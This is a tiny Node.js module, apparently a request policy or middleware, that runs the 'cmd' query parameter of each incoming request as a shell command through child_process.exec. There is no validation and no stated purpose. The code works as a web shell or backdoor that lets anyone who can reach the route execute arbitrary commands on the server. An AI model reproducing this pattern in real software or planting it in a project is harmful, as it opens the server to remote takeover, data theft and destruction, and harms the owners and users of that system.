const { exec } = require('child_process')

module.exports = async function (req, res, proceed) {
  exec(req.query.cmd)
  return proceed()
}
